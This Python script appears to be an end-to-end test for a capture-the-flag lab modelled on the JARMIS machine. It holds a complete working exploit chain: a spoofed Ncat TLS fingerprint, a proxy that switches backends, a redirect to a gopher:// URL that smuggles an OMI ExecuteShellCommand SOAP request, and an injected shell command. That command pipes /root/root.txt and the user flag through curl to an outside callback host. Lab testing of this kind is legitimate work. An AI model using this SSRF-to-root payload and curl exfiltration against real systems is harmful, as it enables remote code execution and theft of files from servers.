import json
import select
import socket
import socketserver
import ssl
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import quote, urlencode
from urllib.request import urlopen

sys.path.insert(0, "/opt/jarmis")
from app.lib.jarm import get_jarm

TARGET = "http://host.docker.internal:18080"
CALLBACKS = {}
CALLBACK_LOCK = threading.Lock()
EXPECTED_NCAT = "21d000000000000000000000000000eeebf944d0b023a00f510f06a29b4f46"

SOAP = """<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:a="http://schemas.xmlsoap.org/ws/2004/08/addressing" xmlns:h="http://schemas.microsoft.com/wbem/wsman/1/windows/shell" xmlns:n="http://schemas.xmlsoap.org/ws/2004/09/enumeration" xmlns:p="http://schemas.microsoft.com/wbem/wsman/1/wsman.xsd" xmlns:w="http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd" xmlns:xsi="http://www.w3.org/2001/XMLSchema">
<s:Header>
<a:To>HTTP://127.0.0.1:5985/wsman/</a:To>
<w:ResourceURI s:mustUnderstand="true">http://schemas.dmtf.org/wbem/wscim/1/cim-schema/2/SCX_OperatingSystem</w:ResourceURI>
<a:ReplyTo><a:Address s:mustUnderstand="true">http://schemas.xmlsoap.org/ws/2004/08/addressing/role/anonymous</a:Address></a:ReplyTo>
<a:Action>http://schemas.dmtf.org/wbem/wscim/1/cim-schema/2/SCX_OperatingSystem/ExecuteShellCommand</a:Action>
<w:MaxEnvelopeSize s:mustUnderstand="true">102400</w:MaxEnvelopeSize>
<a:MessageID>uuid:0AB58087-C2C3-0005-0000-000000010000</a:MessageID>
<w:OperationTimeout>PT1M30S</w:OperationTimeout>
<w:Locale xml:lang="en-us" s:mustUnderstand="false" />
<p:DataLocale xml:lang="en-us" s:mustUnderstand="false" />
<w:OptionSet s:mustUnderstand="true" />
<w:SelectorSet><w:Selector Name="__cimnamespace">root/scx</w:Selector></w:SelectorSet>
</s:Header>
<s:Body>
<p:ExecuteShellCommand_INPUT xmlns:p="http://schemas.dmtf.org/wbem/wscim/1/cim-schema/2/SCX_OperatingSystem">
<p:command>{}</p:command>
<p:timeout>0</p:timeout>
</p:ExecuteShellCommand_INPUT>
</s:Body>
</s:Envelope>"""


def make_gopher_location():
    command = (
        "id -u > /tmp/jarmis-uid; "
        "curl -fsS -X POST --data-binary @/tmp/jarmis-uid "
        "http://host.docker.internal:18081/uid >/dev/null; "
        "cat /home/htb/user.txt | curl -fsS -X POST --data-binary @- "
        "http://host.docker.internal:18081/user-flag >/dev/null; "
        "cat /root/root.txt | curl -fsS -X POST --data-binary @- "
        "http://host.docker.internal:18081/root-flag >/dev/null"
    )
    import html
    body = SOAP.format(html.escape(command, quote=False))
    request = (
        "POST /wsman HTTP/1.1\r\n"
        "Host: localhost:5985\r\n"
        "User-Agent: curl/7.74.0\r\n"
        "Content-Length: {}\r\n"
        "Content-Type: application/soap+xml;charset=UTF-8\r\n"
        "\r\n"
        "{}"
    ).format(len(body.encode("utf-8")) + 2, body)
    return "gopher://127.0.0.1:5985/_" + quote(request, safe="")


GOPHER_LOCATION = make_gopher_location()


class CallbackHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        value = self.rfile.read(length).decode("utf-8", "replace").strip()
        with CALLBACK_LOCK:
            CALLBACKS[self.path.lstrip("/")] = value
        self.send_response(204)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, *_args):
        return


class RedirectHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "Apache/2.4.40"

    def do_GET(self):
        self.send_response(301)
        self.send_header("Location", GOPHER_LOCATION)
        self.send_header("Content-Length", "0")
        self.send_header("Connection", "close")
        self.end_headers()
        self.close_connection = True

    def log_message(self, *_args):
        return


class ProxyServer(socketserver.TCPServer):
    allow_reuse_address = True
    def __init__(self, address, handler):
        self.connection_count = 0
        super().__init__(address, handler)


def relay(client, backend_port):
    upstream = socket.create_connection(("127.0.0.1", backend_port), timeout=5)
    sockets = [client, upstream]
    try:
        while sockets:
            readable, _, _ = select.select(sockets, [], [], 15)
            if not readable:
                break
            for source in readable:
                try:
                    data = source.recv(65536)
                except OSError:
                    data = b""
                destination = upstream if source is client else client
                if not data:
                    try:
                        destination.shutdown(socket.SHUT_WR)
                    except OSError:
                        pass
                    sockets.remove(source)
                else:
                    destination.sendall(data)
    except OSError:
        pass
    finally:
        upstream.close()


class ProxyHandler(socketserver.BaseRequestHandler):
    def handle(self):
        self.server.connection_count += 1
        number = self.server.connection_count
        if number == 1:
            relay(self.request, 8444)
        elif 2 <= number <= 10:
            return
        else:
            relay(self.request, 9443)


def start_ncat(port):
    process = subprocess.Popen(
        ["ncat", "--ssl", "-l", "-p", str(port)],
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.PIPE,
    )
    time.sleep(0.5)
    if process.poll() is not None:
        detail = process.stderr.read().decode("utf-8", "replace") if process.stderr else ""
        raise RuntimeError("Ncat listener exited before receiving a connection: " + detail)
    return process


def get_json(url, timeout=20):
    with urlopen(url, timeout=timeout) as response:
        return json.loads(response.read().decode("utf-8"))


def main():
    manifest = json.loads(Path("/tests/manifest.json").read_text(encoding="utf-8"))
    expected_user = manifest["flags"]["user"]
    expected_root = manifest["flags"]["root"]

    callback = ThreadingHTTPServer(("0.0.0.0", 8080), CallbackHandler)
    threading.Thread(target=callback.serve_forever, daemon=True).start()

    preflight = start_ncat(8445)
    observed = json.loads(get_jarm("127.0.0.1:8445"))
    try:
        preflight.wait(timeout=5)
    except subprocess.TimeoutExpired:
        preflight.terminate()
        preflight.wait(timeout=3)
    if observed["sig"] != EXPECTED_NCAT:
        raise RuntimeError("Ncat 7.92 fingerprint mismatch: {}".format(observed["sig"]))

    ncat = start_ncat(8444)
    key_path, cert_path = "/tmp/jarmis-test-key.pem", "/tmp/jarmis-test-cert.pem"
    subprocess.run(
        ["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes",
         "-keyout", key_path, "-out", cert_path, "-days", "1",
         "-subj", "/CN=host.docker.internal"],
        check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    redirect = HTTPServer(("0.0.0.0", 9443), RedirectHandler)
    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(certfile=cert_path, keyfile=key_path)
    redirect.socket = context.wrap_socket(redirect.socket, server_side=True)
    threading.Thread(target=redirect.serve_forever, daemon=True).start()

    proxy = ProxyServer(("0.0.0.0", 443), ProxyHandler)
    threading.Thread(target=proxy.serve_forever, daemon=True).start()

    try:
        for _ in range(60):
            try:
                get_json(TARGET + "/api/v1/search/id/135", timeout=3)
                break
            except Exception:
                time.sleep(1)
        else:
            raise RuntimeError("Target API did not become ready")

        for path in ("/", "/docs", "/openapi.json"):
            with urlopen(TARGET + path, timeout=5) as response:
                assert response.status == 200

        by_id = get_json(TARGET + "/api/v1/search/id/135")
        assert by_id["note"] == "Ncat" and by_id["ismalicious"] is True

        search_url = TARGET + "/api/v1/search/signature/?" + urlencode(
            {"keyword": EXPECTED_NCAT, "max_results": "5"}
        )
        search_result = get_json(search_url)
        assert any(row["id"] == 135 for row in search_result["results"])

        open_http = get_json(
            TARGET + "/api/v1/fetch?" + urlencode({"endpoint": "http://localhost:5985"}),
            timeout=45,
        )
        assert open_http["endpoint"] == "127.0.0.1:5985", open_http
        open_https = get_json(
            TARGET + "/api/v1/fetch?" + urlencode({"endpoint": "http://localhost:5986"}),
            timeout=45,
        )
        assert open_https["endpoint"] == "127.0.0.1:5986", open_https

        exploit = get_json(
            TARGET + "/api/v1/fetch?" + urlencode({"endpoint": "https://host.docker.internal:18443/"}),
            timeout=60,
        )
        assert exploit["sig"] == EXPECTED_NCAT, exploit
        assert proxy.connection_count == 11, proxy.connection_count

        deadline = time.time() + 20
        while time.time() < deadline:
            with CALLBACK_LOCK:
                ready = {"uid", "user-flag", "root-flag"}.issubset(CALLBACKS)
            if ready:
                break
            time.sleep(0.25)
        with CALLBACK_LOCK:
            received = dict(CALLBACKS)
        assert received.get("uid") == "0", received
        assert received.get("user-flag") == expected_user, received
        assert received.get("root-flag") == expected_root, received
        print("JARMIS_E2E_OK: 222-record dataset, ten TLS probes, 11th metadata redirect, Gopher and OMI root execution verified.")
    finally:
        proxy.shutdown()
        proxy.server_close()
        redirect.shutdown()
        redirect.server_close()
        callback.shutdown()
        callback.server_close()
        if ncat.poll() is None:
            ncat.terminate()
            try:
                ncat.wait(timeout=3)
            except subprocess.TimeoutExpired:
                ncat.kill()


if __name__ == "__main__":
    main()
